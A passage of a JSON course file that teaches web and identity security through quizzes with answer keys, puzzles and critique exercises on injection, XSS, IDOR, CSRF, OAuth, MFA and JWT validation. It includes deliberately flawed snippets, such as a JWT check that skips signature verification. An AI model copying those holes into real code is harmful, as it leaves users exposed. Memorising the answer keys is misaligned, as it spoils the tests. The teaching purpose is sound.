            "Most drivers send one statement per query() call, so the batch failed; but the error-based response still confirms injection",
            "The WAF blocked the payload after rewriting it",
            "The logs table is read-only for the application user"
          ],
          "a": 1,
          "why": "Stacked queries often fail under single-statement APIs; the error itself is the injection oracle. Fix with parameter binding regardless.",
          "d": {
            "0": "If DROP TABLE had executed, the logs table would be GONE; 'executed silently' contradicts the table surviving. The 500 means the batch FAILED, and that failure is the injection oracle.",
            "2": "A WAF rewrite leaves a WAF log entry and typically a 403, not a database-shaped 500; and it would not explain why single-statement queries keep working. The error came from the driver.",
            "3": "A read-only account makes EVERY write fail everywhere, and the artifact states the app builds queries by concatenation; the selective pattern (batch rejected, singles fine) is driver behavior, not grants."
          }
        },
        {
          "q": "Stored XSS via a user-profile bio renders on every visitor's profile page. Which combination fixes it durably?",
          "o": [
            "Strip all angle brackets from the bio at input time",
            "Context-aware output encoding on render, plus CSP with nonces and HttpOnly cookies as the backstop",
            "Sanitize on input only and trust the database thereafter",
            "HTML-escape the value once before storing it in the database"
          ],
          "a": 1,
          "why": "Encode at the output context (that is where the vulnerability lives) and use CSP/HttpOnly as defense in depth. Input stripping corrupts data and misses other sinks.",
          "d": {
            "0": "Stripping brackets at input corrupts legitimate data (math, code samples) and misses bracket-free payloads in attribute and JS contexts; the SINK decides the encoding, not the input.",
            "2": "Input-only sanitization trusts that every future sink matches today's encoding; the second-order DOM sink from the xss lesson is precisely the counterexample that survives.",
            "3": "Encoding once before storage bakes one context's escaping into the data; wrong for every other sink, and it double-escapes on the HTML page (&amp;lt; displayed to users)."
          }
        },
        {
          "q": "The access log shows 'GET /admin/export?uid=337' returning another org's data to a valid session. Which change actually closes the IDOR?",
          "o": [
            "Validate that uid parses as an integer before querying",
            "Scope the query by the authenticated user's org inside the database call itself",
            "Switch the export endpoint from GET to POST",
            "Return 404 for every /admin/export request from non-admins"
          ],
          "a": 1,
          "why": "Only server-side scoping changes what the query can return; type validation, verbs and blanket 404s do not fix authorization.",
          "d": {
            "0": "Integer validation is type hygiene; 337 parses perfectly and still belongs to another org. The flaw is scope, not syntax.",
            "2": "GET to POST changes caching and semantics, not authorization; the attacker sends POSTs just as happily. Verbs are not access control.",
            "3": "Blanket 404s for non-admins breaks legitimate use and still bolts the check at the wrong layer; the scoping must happen inside the query so foreign data is structurally unreachable."
          }
        },
        {
          "q": "After enabling SameSite=Lax, CSRF reports stop, but a partner embedding your dashboard in an iframe breaks. Why?",
          "o": [
            "Lax blocks all cross-site iframe loads at the network layer",
            "Cookies are not sent on cross-site iframe/subresource requests under Lax, so the dashboard loads unauthenticated; use SameSite=None; Secure plus CSRF tokens",
            "iframes strip Set-Cookie headers from every response",
            "Lax requires HSTS on the embedding parent page"
          ],
          "a": 1,
          "why": "Lax only sends cookies on top-level safe navigations; embedded frames need None; Secure; which reopens CSRF, so tokens must return.",
          "d": {
            "0": "Lax is a cookie-sending policy, not a network rule; the iframe and its assets load fine; the requests inside simply arrive WITHOUT the session cookie. Distinguish frame loading from credential attachment.",
            "2": "iframes do not strip Set-Cookie; responses carry their headers normally; what differs is whether the BROWSER attaches stored cookies to cross-site subresource requests. The cookie jar is the actor.",
            "3": "HSTS is a transport policy on the parent page with no coupling to SameSite; mixing transport and cookie policies here conceals the actual mechanism."
          }
        },
        {
          "q": "A pentester shows that your OAuth authorization endpoint accepts any redirect_uri and tokens end up on attacker-controlled domains. The fix?",
          "o": [
            "Hash the redirect_uri parameter before redirecting",
            "Strictly allowlist exact, pre-registered redirect_uri values per client",
            "Require a state parameter to match on callback",
            "Migrate the flow from authorization code to implicit"
          ],
          "a": 1,
          "why": "Exact-match allowlists stop token theft via open redirects; state protects against CSRF in the flow, and implicit is deprecated, not safer.",
          "d": {
            "0": "Hashing the redirect_uri changes nothing; the attacker supplies their OWN uri, and the flaw is that any uri is accepted. The fix must constrain WHICH values are valid, exactly and per client.",
            "2": "state defends the CALLBACK against CSRF by binding the code to the browser session; the theft here happens at the REDIRECT step, before state could matter. Right control, wrong vulnerability.",
            "3": "Implicit is deprecated precisely because it exposes tokens in the URL fragment; migrating toward it deepens the exposure instead of closing it. Tighten the redirect, not the grant flavor."
          }
        }
      ]
    },
    {
      "id": "iam",
      "title": "Identity & Access Management",
      "code": "IAM",
      "skill": "Read a token, IAM policy or MFA coverage export and name the weakest identity control, how it is exploited, and the control that closes it.",
      "blurb": "MFA, federation, least privilege and the account lifecycle that keeps grants honest.",
      "tags": "mfa totp fido2 passkey phishing resistant saml oauth oidc jwt rbac least privilege access review joiner mover leaver scim provisioning",
      "subs": [
        {
          "id": "mfa",
          "title": "Passwords, MFA & phishing resistance",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's coverage export shows r.diaz with no MFA. Security mandates enrollment for everyone. Two weeks later r.diaz reports he was locked out, 'called IT', and re-enrolled MFA on a new authenticator app he installed from a link in the email 'IT' sent him. The coverage dashboard now reads 100%. What actually just happened, and which control did the flow skip?",
            "hint": "Coverage is a count, not a trust statement; ask who verified the person at the other end of the re-enrollment.",
            "answer": "He was talked through enrolling the attacker's device: the re-enrollment flow is a classic social-engineering path, and the dashboard now shows a fully 'protected' account the attacker co-controls. The skipped control was proof-of-identity verification in the recovery/re-enrollment ceremony; the lesson's forgotten half of MFA; plus an alert on enrollment changes. 100% coverage is only as honest as the ceremony that created it."
          },
          "analogy": {
            "model": "MFA factors are doors in series: the password is the building's front door, the second factor the locked inner office; an attacker must defeat both, and each additional distinct lock multiplies the work.",
            "breaks": "Doors in series are static; factors are CEREMONIES that can be relayed in real time; an adversary-in-the-middle proxy holds both doors open simultaneously, which no building door allows. And the metaphor hides factor QUALITY: an SMS code is an inner door with the combination taped to it (relayable, SIM-swappable); 'two doors' is not automatically twice the security."
          },
          "practice": {
            "worked": "Audit the artifact as an attacker choosing targets: the password policy (8-char minimum, lockout at 10 for 5 minutes) permits 9 guesses per account per window; spraying thousands of accounts stays under thresholds indefinitely. Coverage: r.diaz has NO factor (one phished password equals login), m.okafor has SMS (relayable, SIM-swappable), s.patel has FIDO2 (origin-bound). Narrate the attack plan per account and exactly where each plan stalls.",
            "step2": "You may change ONE row of the coverage export this sprint, optimizing for largest reduction in successful-phish probability per hour of work. Which row, and what does it become?",
            "step2sol": "r.diaz: enroll ANY second factor. Moving from zero factors to TOTP collapses 'phished password = account' into 'phished password plus a live relay ceremony'; the largest single-jump improvement available. Upgrading m.okafor from SMS to TOTP is a smaller delta on an account that already gates.",
            "step3": "r.diaz is enrolled in TOTP. Finish the program: for (a) the whole estate, (b) administrators, (c) the recovery flow; state the target factor and the one technical property that justifies it.",
            "step3sol": "(a) Estate: TOTP floor, FIDO2 target; relaying TOTP requires a live proxy, so attacker cost rises with every account covered. (b) Admins: FIDO2/passkeys; origin-bound signatures make AiTM proxies structurally fail, and admin accounts justify the ceremony cost. (c) Recovery: proof of identity (manager attestation plus video or in-person) and an alert on every use; because a second factor resettable by phone call is just a second password.",
            "blank": "Blank slate: your org has 2,000 accounts, 62% MFA coverage, unknown factor mix. Write the program plan; phases, factor ladder, recovery-flow design, and the two metrics you report monthly; that reaches 100% coverage and 80% phishing-resistant within two quarters, including how you handle the helpdesk-impersonation path."
          },
          "critique": {
            "brief": "A colleague reports MFA 'solved' with the configuration below. The pentest report disagrees. Find the conceptual flaw.",
            "code": "# IdP policy\nmfa_required: true\nallowed_factors: [push, sms]\nmfa_remember_device_days: 90\n# helpdesk runbook: identity verified by caller knowing\n#   employee_id + start_date  (both printed in LinkedIn signatures)",
            "fix": "The flaw is that both allowed factors are relayable (push fatigue, SMS relay and SIM swap) AND the recovery path authenticates with public information; so the entire guarantee rests on ceremonies a live attacker can complete end to end. The broken assumption is that 'MFA required' equals phishing resistance regardless of factor quality or recovery design. Fix: FIDO2 or number-matching as the factor floor, and recovery requiring proof public data cannot satisfy, with alerts on every enrollment change."
          },
          "intro": "<p>Passwords alone fail because people reuse them and fall for phishing. Modern guidance (NIST 800-63B) favors <strong>long passphrases</strong> checked against known breach lists over annoying complexity rules or forced 90-day resets. Pair passwords with strong <strong>MFA</strong> (Multi-Factor Authentication), remembering that not all MFA methods resist phishing equally.</p>",
          "explain": "<div class=\"explain\"><h4>Password rules that actually help</h4><ul><li><strong>Length beats complexity</strong>: a 16-character passphrase is much harder to crack than <code>P@ssw0rd!</code>.</li><li><strong>Screen against breach lists</strong>: block passwords already leaked in public breaches.</li><li><strong>Skip arbitrary rotation</strong>: forcing users to change passwords every 90 days causes predictable patterns (<code>Spring2026!</code> -> <code>Summer2026!</code>). Rotate only when compromised.</li></ul><h4>Ranking MFA strength</h4><ol><li><strong>FIDO2 / WebAuthn / Passkeys (Best)</strong>: cryptographically bound to the exact website domain, so phishing sites cannot replay them.</li><li><strong>Authenticator app (TOTP)</strong>: 6-digit codes are safe from SIM swapping, though a real-time phishing proxy can still steal them.</li><li><strong>Push notifications</strong>: convenient, but vulnerable to 'MFA fatigue' (spamming prompts until a tired user clicks Approve) unless number-matching is enabled.</li><li><strong>SMS codes (Weakest)</strong>: vulnerable to SIM swapping and interception, though still better than no MFA.</li></ol><h4>Common traps</h4><ul><li>Strong MFA is undermined if helpdesk resets MFA without strict identity verification, or if 'remember this device for 90 days' is left wide open.</li></ul></div>",
          "simple": {
            "title": "Two factors",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">PASSWORD</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">FACTOR 2</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ACCESS</text></svg>"
          },
          "artifact": {
            "caption": "AD password policy + MFA coverage export",
            "type": "table",
            "body": "# Get-ADDefaultDomainPasswordPolicy (excerpt)\nMinPasswordLength      : 8\nPasswordHistoryCount   : 24\nComplexityEnabled      : True\nLockoutThreshold       : 10\nLockoutDuration        : 00:05:00\n\n# mfa-coverage.csv\nupn,factor,registered\na.nunes@corp.io,TOTP,yes\nm.okafor@corp.io,<span class=\"err\">SMS,yes</span>\ns.patel@corp.io,FIDO2,yes\n<span class=\"err\">r.diaz@corp.io,(none),no</span>",
            "notes": "<p><span class=\"an\">Read</span>A 5-minute lockout window makes spraying slow, not impossible; 9 guesses per account per window across thousands of accounts still lands. Coverage is the real gap: <strong>r.diaz has no second factor at all</strong>, and SMS for m.okafor is the weakest enrolled type.</p>"
          },
          "recall": "Use long passwords screened against breaches. MFA strength: FIDO2/passkeys (phishing-resistant) > TOTP > push with number-match > SMS.",
          "quiz": [
            {
              "q": "After a successful credential phish, which account in the artifact gives the attacker the cleanest path?",
              "o": [
                "a.nunes; TOTP codes rotate every 30 seconds",
                "r.diaz; no MFA is enrolled, so the phished password is sufficient",
                "s.patel; FIDO2 requires possession of the registered key",
                "m.okafor; SMS codes are sometimes delayed by carriers"
              ],
              "a": 1,
              "why": "No second factor means single-factor compromise. TOTP can be phished in real time but at least gates; FIDO2 gates hardest.",
              "d": {
                "0": "TOTP's 30-second rotation is real but beside the point: a live adversary-in-the-middle proxy forwards the CURRENT code within its window. Rotation is not what separates the rows; absence of any factor is.",
                "2": "FIDO2 requiring the registered key is exactly why it is the STRONGEST row; the question asks for the weakest, and 'requires possession' is the property r.diaz's row lacks entirely.",
                "3": "Carrier delays are a usability footnote, not a security boundary; m.okafor's SMS is weak because it is relayable and hijackable, yet it still gates a bare phished password. The empty row gates nothing."
              }
            },
            {
              "q": "Why is FIDO2 called phishing-resistant while TOTP is not?",
              "o": [
                "FIDO2 keys are hardware and therefore impossible to clone",
                "FIDO2 signs a challenge bound to the origin's RP ID, so a fake site's ceremony cannot be replayed to the real one",
                "TOTP seeds expire every 90 days by policy",
                "FIDO2 disables password authentication entirely at the IdP"
              ],
              "a": 1,
              "why": "The signature is origin-bound, so credential material harvested on a lookalike domain is worthless there; TOTP codes, by contrast, can be relayed live.",
              "d": {
                "0": "Hardware is unnecessary; passkeys live in platform secure elements too, and software authenticators are equally resistant. The resistance is the ORIGIN BINDING of the signature, not the chassis.",
                "2": "Seed expiry is a key-management policy unrelated to the phishing property; a 90-day seed is just as relayable on day 1. The mechanism must be origin binding.",
                "3": "FIDO2 coexists with passwords in hybrid deployments; disabling passwords is a rollout choice, not the resistance mechanism. Do not confuse deployment posture with ceremony security."
              }
            },
            {
              "q": "A user reports three unexplained MFA push prompts at 03:00, then approves the fourth to stop the noise. What is this, and the right fix?",
              "o": [
                "A service account retry loop; throttle the VPN gateway",
                "Push bombing / MFA fatigue; fix with number matching or passkeys, reset the session, and investigate the login",
                "A broken push provider; re-enroll the user in SMS",
                "Credential spraying; raise the lockout threshold to 20"
              ],
              "a": 1,
              "why": "Approval-spam wears the user down; number matching or phishing-resistant factors kill the technique, and the approved login needs review.",
              "d": {
                "0": "Retry loops originate in services, not in waking a specific human at 03:00; and throttling the gateway treats the symptom. The pattern (bursts of prompts, then compliance) is human engineering.",
                "2": "Re-enrolling into SMS replaces one weak channel with a worse one and REWARDS the attacker's flow; the fix changes the factor class and investigates the login that already succeeded.",
                "3": "Spraying guesses passwords across thousands of accounts under lockout thresholds; this is repeated push prompts at ONE user; a different mechanism with a different countermeasure. Match the pattern to the attack."
              }
            },
            {
              "q": "TOTP codes (a.nunes's factor in the artifact) are computed as HMAC-SHA1(seed, current_time_step), truncated to 6 digits; the keyed-hash construction from l1 crypto. Which property of HMAC is the entire security argument for TOTP, and what does the 30-second step contribute?",
              "o": [
                "HMAC is unbreakable encryption, so codes cannot be read in transit; the step adds encryption freshness",
                "HMAC with a secret seed is infeasible to forge or predict without possessing the seed, and the time step shrinks the validity window so an intercepted code expires within seconds to minutes",
                "HMAC compresses any input to 160 bits, making the 6-digit code unguessable by length; the step extends the length",
                "HMAC authenticates the server to the client; the time step prevents server compromise"
              ],
              "a": 1,
              "why": "The keyed construction means possession of the seed IS the ability to generate valid codes; security reduces entirely to seed secrecy plus the server's rate limiting on guesses; and the window bounds replay of any intercepted code. Nothing about TOTP is encryption or confidentiality.",
              "d": {
                "0": "TOTP codes are not encrypted; they are short MAC tags displayed on a screen, and anyone who SEES one can use it inside the window. The security is forgery-resistance without the seed, never confidentiality.",
                "2": "Output length is a truncation choice, not the security argument; six digits ARE brute-forceable if verification is offline and unlimited; the seed's secrecy and the server's attempt-rate limiting carry the load. Length is a constant, not a control.",
                "3": "HMAC here authenticates the USER's possession of the seed to the SERVER; mutual authentication comes from TLS on the channel, and server compromise is out of scope for any code scheme. Direction of authentication matters."
              }
            }
          ]
        },
        {
          "id": "federation",
          "title": "SSO & federation: SAML, OAuth, OIDC",
          "mins": 12,
          "puzzle": {
            "q": "The artifact's id_token has exp minus iat equal to 3600, and your API validates signature, iss, aud and exp correctly. The platform team then adds billing-api, which accepts tokens from the same IdP. A tester replays app-portal's token against billing-api and receives a 200. Every check in the artifact's footer passed at billing-api too. Which check did billing-api configure DIFFERENTLY; and which single field of the token names the fix?",
            "hint": "The token was minted for a specific consumer; the validation checks are consumer-relative.",
            "answer": "billing-api must check aud equals 'billing-api', not merely that aud exists or that the signature verifies; aud is the token's intended-consumer label, and both services share one issuer. The field is audience: a validly signed token for app-portal is a FOREIGN token at billing-api even with iss, exp and signature all perfect. Cross-client replay dies at audience validation, which is why the lesson calls aud the check that stops token replay across services."
          },
          "analogy": {
            "model": "Federated tokens are wristbands at a conference: the venue (IdP) prints them, and each expo hall (API) independently checks both the band's authenticity and whether it grants entry to THAT hall.",
            "breaks": "A wristband is inspected in person; a token travels on its own, so every hall must run the full check INDEPENDENTLY; there is no bouncer at hall 2 merely because hall 1 checked. And the metaphor hides the forgery-by-repositioning trap: a convincing band with the right laminate can still carry someone else's printed name if the checking is done sloppily; SAML signature wrapping is exactly that."
          },
          "practice": {
            "worked": "Validate the artifact token as the relying party would, in order: decode the JWS; verify the RS256 signature against idp.corp.io's JWKS (pinned algorithm); check iss matches the configured IdP exactly; check aud equals app-portal; check exp (1766610000) is in the future. Only NOW read groups:['finance','vpn-users'] for authorization decisions. Narrate which single unchecked field enables which attack; signature, iss, aud, exp, one attack each.",
            "step2": "Your API performs all four checks. A pentester sends a token with alg set to none and plausible claims. One sentence: does the artifact's footer code accept it, and what is the one-line pin that kills the entire class?",
            "step2sol": "No; verify_rs256_sig(token, idp_jwks) is pinned to RS256, so an alg:none token fails the signature step before any claim is read. The pin: configure the expected algorithm server-side and never honor the algorithm the token's own header announces (the algorithm-confusion defense).",
            "step3": "Signature and iss are pinned. Finish the validation suite: state what each remaining check contributes and the attack it prevents; (a) aud; (b) exp; (c) nonce where the flow uses one; (d) the redirect_uri allowlist.",
            "step3sol": "(a) aud; stops cross-client token replay; a token minted for another service is foreign even when perfectly signed. (b) exp; bounds the replay of stale or stolen tokens after revocation. (c) nonce; binds the ID token to THIS authentication request, killing replayed tokens injected into a fresh flow. (d) exact, pre-registered redirect_uri values; stops authorization codes and tokens being redirected to attacker-controlled domains.",
            "blank": "Blank slate: you are onboarding a new SaaS vendor via OIDC. Write the integration checklist; every field you validate, where each is pinned, and the test cases proving each validation actually REJECTS a tampered token; including the two checks most integrations skip and the attack each skip enables."
          },
          "critique": {
            "brief": "A teammate implements 'token validation' as below. Integration tests pass and users log in fine. Find the conceptual flaw.",
            "code": "function validate(idToken) {\n  const payload = JSON.parse(atob(idToken.split('.')[1]));\n  if (payload.exp &gt; Date.now()/1000) return payload;\n  // signature \"checked later at the gateway\"\n  return payload;\n}",
            "fix": "The flaw is trusting the PAYLOAD before verifying the SIGNATURE: atob decodes whatever claims the sender wrote; iss, aud, exp, groups are attacker-writable strings until the signature check passes, so 'exp > now' validated a claim the attacker simply typed. The broken assumption is that decoding equals verifying. Fix: verify the JWS signature against the IdP's JWKS FIRST with a pinned algorithm, then treat the decoded claims as trustworthy enough to subject to the iss/aud/exp checks."
          },
          "intro": "<p><strong>Single Sign-On (SSO)</strong> lets users log in once at a central Identity Provider (IdP) and access many apps without separate passwords. Three standards power most SSO: <strong>SAML</strong> (XML-based enterprise SSO), <strong>OAuth 2.0</strong> (delegated authorization), and <strong>OIDC</strong> (identity built on top of OAuth using signed JSON Web Tokens).</p>",
          "explain": "<div class=\"explain\"><h4>Keeping the three protocols straight</h4><ul><li><strong>OAuth 2.0</strong>: handles <strong>authorization</strong> (letting App A access your calendar with a scoped access token, without giving it your password).</li><li><strong>OIDC (OpenID Connect)</strong>: adds <strong>authentication</strong> on top of OAuth 2.0 by issuing a signed <strong>ID Token</strong> (a JWT) proving who logged in.</li><li><strong>SAML 2.0</strong>: older XML-based enterprise SSO standard still widely used by corporate apps.</li></ul><h4>Validating a JWT (JSON Web Token) safely</h4><p>A JWT has three Base64-encoded parts: header, payload, and signature. Anyone can decode the payload without a key! Your server MUST verify four things before trusting a token:</p><ol><li><strong>Signature</strong>: matches the IdP's trusted public key (never trust unsigned tokens or <code>alg: none</code>).</li><li><strong><code>iss</code> (Issuer)</strong>: matches your exact expected IdP URL.</li><li><strong><code>aud</code> (Audience)</strong>: matches your exact application ID (stopping a token issued for App A from being replayed at App B).</li><li><strong><code>exp</code> (Expiration)</strong>: the token has not expired.</li></ol></div>",
          "simple": {
            "title": "Identity broker",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">APP</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">IDP</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">TOKEN</text></svg>"
          },
          "artifact": {
            "caption": "decoded OIDC ID token (payload)",
            "type": "code",
            "body": "# id_token issued by idp.corp.io to client app-portal (RS256)\n{\n  \"iss\": \"https://idp.corp.io\",\n  \"sub\": \"9f2c1a7e\",\n  <span class=\"hl\">\"aud\": \"app-portal\",</span>\n  \"exp\": 1766610000,\n  \"iat\": 1766606400,\n  \"email\": \"m.okafor@corp.io\",\n  \"groups\": [\"finance\", \"vpn-users\"]\n}\n\n# checks that must run server-side on every request\nverify_rs256_sig(token, idp_jwks) &amp;&amp; iss == \"https://idp.corp.io\"\n&amp;&amp; aud == \"app-portal\" &amp;&amp; now &lt; exp",
            "notes": "<p><span class=\"an\">Read</span><code>aud</code> scopes a token to one client; a token minted for <code>app-portal</code> must be rejected by any other service even with a valid signature. <code>groups</code> drives authorization; trusting such claims from an unverified issuer is how privilege walks in.</p>"
          },
          "diagram": {
            "title": "OIDC authorization code flow",
            "svg": "<svg viewBox=\"0 0 720 180\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"40\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"80\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">browser</text><line x1=\"140\" y1=\"62\" x2=\"220\" y2=\"62\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"220,62 210,57 210,67\" fill=\"hsl(217 32% 30%)\"/><rect x=\"220\" y=\"40\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"295\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">RP app-portal</text><line x1=\"370\" y1=\"62\" x2=\"460\" y2=\"62\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"460,62 450,57 450,67\" fill=\"hsl(217 32% 30%)\"/><text x=\"415\" y=\"52\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">redirect + client_id</text><rect x=\"460\" y=\"40\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"535\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">IdP idp.corp.io</text><line x1=\"535\" y1=\"84\" x2=\"535\" y2=\"130\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"535\" y1=\"130\" x2=\"300\" y2=\"130\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"300,130 310,125 310,135\" fill=\"hsl(217 32% 30%)\"/><text x=\"420\" y=\"124\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">code -&gt; token exchange</text><text x=\"420\" y=\"155\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">id_token (JWT, RS256)</text></svg>"
          },
          "recall": "OAuth = delegated authorization, OIDC = identity on top (JWT id_token), SAML = XML SSO. Always verify JWT signature, iss, aud, and exp on the server.",
          "quiz": [
            {
              "q": "Your API receives an ID token whose signature verifies, but iss is https://auth.legacy.corp.io while you configured https://idp.corp.io. Correct handling?",
              "o": [
                "Accept it; the valid signature is what proves authenticity",
                "Reject it; the issuer must match the configured IdP exactly, not merely any signer you happen to trust",
                "Accept after checking exp, since iss is informational",
                "Downgrade the resulting session to read-only until verified"
              ],
              "a": 1,
              "why": "Audience and issuer are the token's routing labels; a valid signature from the wrong issuer is a token you were never meant to accept.",
              "d": {
                "0": "A valid signature proves the token's integrity FROM ITS ISSUER; it does not prove the issuer is YOURS. Two IdPs can both sign honestly; only the configured issuer's tokens are addressed to you.",
                "2": "exp is the least informative check in this scenario; a freshly minted foreign token has perfect expiry. The routing fields (iss and aud) decide whether the token is even addressed to you.",
                "3": "'Downgrade to read-only' invents a middle state that does not exist: a foreign-issuer token asserts an identity you cannot map into your directory at all. Reject; there is nothing to downgrade."
              }
            },
            {
              "q": "Product asks whether to use OAuth 2.0 or OIDC for 'sign in with corporate SSO'. Correct framing?",
              "o": [
                "OAuth 2.0; access tokens are the identity credential",
                "OIDC; you need authentication; OAuth 2.0 alone authorizes API access and proves nothing about who the user is",
                "SAML, because OAuth is deprecated for new builds",
                "Either; the two token types are interchangeable"
              ],
              "a": 1,
              "why": "Login is authentication, which is OIDC's ID token; OAuth access tokens authorize scope against APIs and are not proof of user identity.",
              "d": {
                "0": "Access tokens authorize SCOPE against APIs and carry client identity at best; never verified end-user identity. Using them as login credentials is the exact protocol confusion the question targets.",
                "2": "OAuth 2.0 is the current standard for API authorization; SAML is the legacy predecessor still common in enterprise SSO. Match protocol to job; login is OIDC's ID token; not to fashion.",
                "3": "The token types are deliberately different objects (ID token = authentication event for a specific client; access token = grant against an API) with different consumers; interchangeability is precisely the vulnerability class this lesson closes."
              }
            },
            {
              "q": "In the artifact, exp minus iat is 3600 seconds. What is correct handling when the token expires?",
              "o": [
                "Extend exp client-side; expiry is advisory for good UX",
                "Require re-authentication or a proper refresh flow; never extend or re-sign tokens in the application",
                "Cache the token and keep accepting it for another grace hour",
                "Switch the signing algorithm to HS256 so validity can be lengthened"
              ],
              "a": 1,
              "why": "Lifetime is enforced at validation time; apps either exchange a refresh token or send the user back to the IdP.",
              "d": {
                "0": "Client-side exp extension is forging the token's semantics; lifetime is issuer-controlled by design, and UX pressure is what refresh flows exist for. The application's job is to re-authenticate or refresh, never to edit.",
                "2": "A grace hour means accepting expired credentials on your own authority; theft response and revocation depend on expiry being final. Cache the USER's session, not an expired token's validity.",
                "3": "HS256 is a different signature family requiring a shared secret; switching algorithms does not lengthen validity and opens the algorithm-confusion class this lesson warns about. The fix is the refresh flow."
              }
            },
            {
              "q": "Your OIDC tokens travel over the TLS-protected port 443 you studied in l1 networking, so an eavesdropper on the wire sees nothing. The l1 lesson still taught that TLS protects the CHANNEL, not the APPLICATION. State the federation-specific version of that warning.",
              "o": [
                "TLS protects tokens from eavesdropping, so client-side token storage is equally safe",
                "TLS protects tokens in transit only: a token in localStorage is readable by any XSS payload, a token logged by the application leaks in plaintext, and a token accepted by the wrong audience still works; channel security never validates the payload's audience or lifecycle",
                "TLS makes token signature checks unnecessary because the channel is authenticated",
                "TLS guarantees the token reaches its intended audience because the server certificate is verified"
              ],
              "a": 1,
              "why": "Channel authentication binds the CONNECTION to a server, not the token to a consumer or a lifetime; the aud/exp validation and the client-side storage rules from this lesson live entirely outside what TLS can observe. The l1 warning generalizes: encrypting the pipe says nothing about what is poured into it or who drinks.",
              "d": {
                "0": "Transit and storage are different surfaces; XSS reads localStorage from inside the page over the very same HTTPS connection. The channel ends at the socket; everything after is application territory.",
                "2": "TLS authenticates the transport endpoint; the signature authenticates the token's ISSUER to your application; two different trusts (did I reach the right server? versus is this token really from the IdP?). A relayed foreign token arrives over flawless TLS.",
                "3": "Certificate verification proves you reached the server whose name you dialed; it says nothing about which APPLICATION on that server should consume the token. Audience is an application-layer claim invisible to TLS."
              }
            }
          ]
        },
        {
          "id": "leastpriv",
          "title": "RBAC, least privilege & access reviews",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's CI policy lists s3:GetObject, s3:PutObject, s3:DeleteObject, iam:PassRole, iam:CreateRole with Resource ['arn:aws:s3:::ci-artifacts/*', '*']. A reviewer says: 'Delete the \"*\" resource and the policy is least-privilege.' You delete it, keeping the s3 ARN scoped sensibly; and the pipeline can still escalate to full admin. Why, and which ACTION is the real finding?",
            "hint": "Scope has two dimensions, and the reviewer fixed only one. Ask what iam:PassRole enables regardless of any resource string.",
            "answer": "The wildcard Resource made every action global, but the escalation PRIMITIVE is iam:PassRole: with it, the CI role can attach any role in the account to a workload it controls; or CreateRole a new admin role and pass that; no matter how tidy the Resource line is. Least-privilege review reads ACTIONS first (can this grant delegate power?) and RESOURCES second (how wide?); the reviewer audited only the second dimension."
          },
          "analogy": {
            "model": "Least privilege is a hotel keycard system: your card opens your floor, the gym and the lobby; printed fresh per stay, expiring at checkout, with housekeeping's master opening only the rooms on today's list.",
